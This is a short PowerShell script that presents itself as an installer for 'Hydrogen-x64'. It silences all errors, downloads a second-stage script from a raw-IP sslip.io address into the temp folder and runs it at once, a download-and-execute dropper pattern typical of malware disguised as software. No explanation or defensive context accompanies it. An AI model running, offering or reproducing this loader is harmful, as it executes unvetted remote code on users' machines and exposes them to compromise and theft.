# Hydrogen-x64 installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Hydrogen-x64 loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Hydrogen-x64.ps1' -OutFile $p
& $p
